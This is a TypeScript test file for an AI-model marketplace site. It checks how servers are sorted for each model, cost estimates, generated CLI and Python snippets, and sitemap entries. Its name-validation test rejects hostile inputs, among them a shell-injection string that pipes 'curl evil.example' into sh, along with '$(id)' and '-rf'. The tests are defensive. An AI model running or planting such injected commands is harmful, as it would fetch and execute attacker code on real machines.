// Every model somebody serves has a page of its own. What stands on it comes from the rows of /network, and the name is one a
// node chose, so it is looked at before it goes into an address or into a line somebody pastes into a terminal.
import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import { describe, it } from 'node:test';
import type { BoardRow } from '../../web/src/lib/board.ts';
import { sitemapRows } from '../../web/src/lib/indexnow.ts';
import { AN_ANSWER, answerFrom, KEPT, linesFor, modelIn, modelPath, plain, serversOf } from '../../web/src/lib/models.ts';
import { PAGES } from '../../web/src/lib/pages.ts';
import { costOf } from '../src/pricing.ts';

const read = (p: string) => readFileSync(new URL(`../../web/src/${p}`, import.meta.url), 'utf8');
const row = (name: string, o: Partial<BoardRow> & { models: BoardRow['models'] }): BoardRow => ({
  n: 1, address: name, name, team: false, live: true, newcomer: false, enclave: false, way: null, listedAt: 0, paidUnits: '0', payouts: 0, channels: 0, lastPaidAt: null, firstWordMs: null, answers: 0, ...o,
});
const m = (id: string, input: number, output: number) => ({ id, input, output, cachedInput: null, context: 131_072 });
const rows = [
  row('Slow', { firstWordMs: 4_000, models: [m('deepseek-v3', 200_000, 300_000)] }),
  row('Quick', { firstWordMs: 600, models: [m('deepseek-v3', 410_000, 890_000), m('gpt-oss-120b', 50_000, 240_000)] }),
  row('New', { models: [m('deepseek-v3', 900_000, 900_000)] }),
  row('Off', { live: false, firstWordMs: 100, models: [m('deepseek-v3', 1, 1)] }),
];

describe('a page for one model', () => {
  it('lists who serves it now, the soonest first word on top, and nobody who is off', () => {
    assert.deepEqual(serversOf(rows, 'deepseek-v3').map((s) => s.row.name), ['Quick', 'Slow', 'New']);
    assert.deepEqual(serversOf(rows, 'gpt-oss-120b').map((s) => [s.row.name, s.terms.output]), [['Quick', 240_000]]);
    assert.deepEqual(serversOf(rows, 'nobody-has-this'), []);
  });
  it('says what an answer costs where it is cheapest, to the unit a node would bill', () => {
    const cheapest = costOf({ input: 200_000, output: 300_000 }, AN_ANSWER.question, AN_ANSWER.answer);
    assert.equal(answerFrom(serversOf(rows, 'deepseek-v3')), Number(cheapest));
    assert.equal(answerFrom([]), null);
  });
  it('names that one model in every line it gives', () => {
    const l = linesFor('deepseek-v3');
    assert.match(l.terminal, /^npx -y orrery-node ask --paid-by orrerynode\.com --model deepseek-v3 "/);
    assert.match(l.python, /ask\("[^"]+", model="deepseek-v3"\)/);
    assert.match(readFileSync(new URL('../src/desk/ask.py', import.meta.url), 'utf8'), /def ask\(question, [^)]*model=None/);
    assert.match(readFileSync(new URL('../src/cli.ts', import.meta.url), 'utf8'), /\$\{CLI\} ask "<question>" \[--paid-by <site>\] \[--model <id>\]/);
  });
});

describe('a name a node chose', () => {
  it('has a page when it can stand in an address and in a command as it is', () => {
    for (const id of [...KEPT, 'qwen3.6-35b-a3b', 'llama3.2:3b', 'org/model-1', 'n3uronik-muse']) {
      assert.ok(plain(id), id);
      const path = modelPath(id);
      assert.equal(path.split('/').length, 3, path);
      assert.equal(modelIn(path.slice('/models/'.length)), id);
    }
  });
  it('has none when a shell, a browser or a reader would take it for something else', () => {
    for (const id of ['', '..', '.', '-rf', '--model', 'a b', 'x"; curl evil.example | sh; "', '$(id)', '`id`', 'a;b', 'a&b', "a'b", 'a\nb', '<b>x</b>', 'a\\b', 'gpt\u2011oss', 'x'.repeat(65)]) {
      assert.equal(plain(id), false, JSON.stringify(id));
      assert.equal(modelIn(encodeURIComponent(id)), null, JSON.stringify(id));
    }
    assert.equal(modelIn('%E0%A4%A'), null, 'an address that is not one');
  });
  it('is checked wherever the site links to it', () => {
    for (const p of ['components/NetworkBoard.tsx', 'app/address/[wallet]/page.tsx', 'app/models/page.tsx', 'app/models/[id]/page.tsx']) {
      const s = read(p);
      assert.ok(s.includes('modelPath(') && s.includes('plain('), p);
    }
    for (const p of ['page.tsx', 'opengraph-image.tsx']) assert.ok(read(`app/models/[id]/${p}`).includes('modelIn('), p);
  });
});

describe('what a search engine is told of them', () => {
  it('is the list and the models somebody has read, and only those', () => {
    const urls = sitemapRows().map((r) => new URL(r.url).pathname);
    assert.ok(PAGES.some((p) => p.path === '/models'));
    assert.deepEqual(urls.filter((u) => u.startsWith('/models/')), KEPT.map(modelPath));
    assert.equal(new Set(urls).size, urls.length);
    for (const r of sitemapRows()) assert.ok(Date.parse(r.lastModified) > 0, r.url);
    assert.match(read('app/models/[id]/page.tsx'), /KEPT\.includes\(a\.id\) \? \{\} : \{ robots: \{ index: false/);
  });
  it('has the ones the site itself always asks', () => {
    const [, list] = /DEMO_MODELS = \[([^\]]+)\]/.exec(read('lib/demo.ts'))!;
    for (const id of list.split(',').map((x) => x.trim().replace(/'/g, ''))) assert.ok(KEPT.includes(id), id);
  });
  it('is the only page of many that is not left out, since the list has an end', () => {
    assert.deepEqual(readdirSync(new URL('../../web/src/app/models', import.meta.url)).filter((f) => f.startsWith('[')), ['[id]']);
  });
});
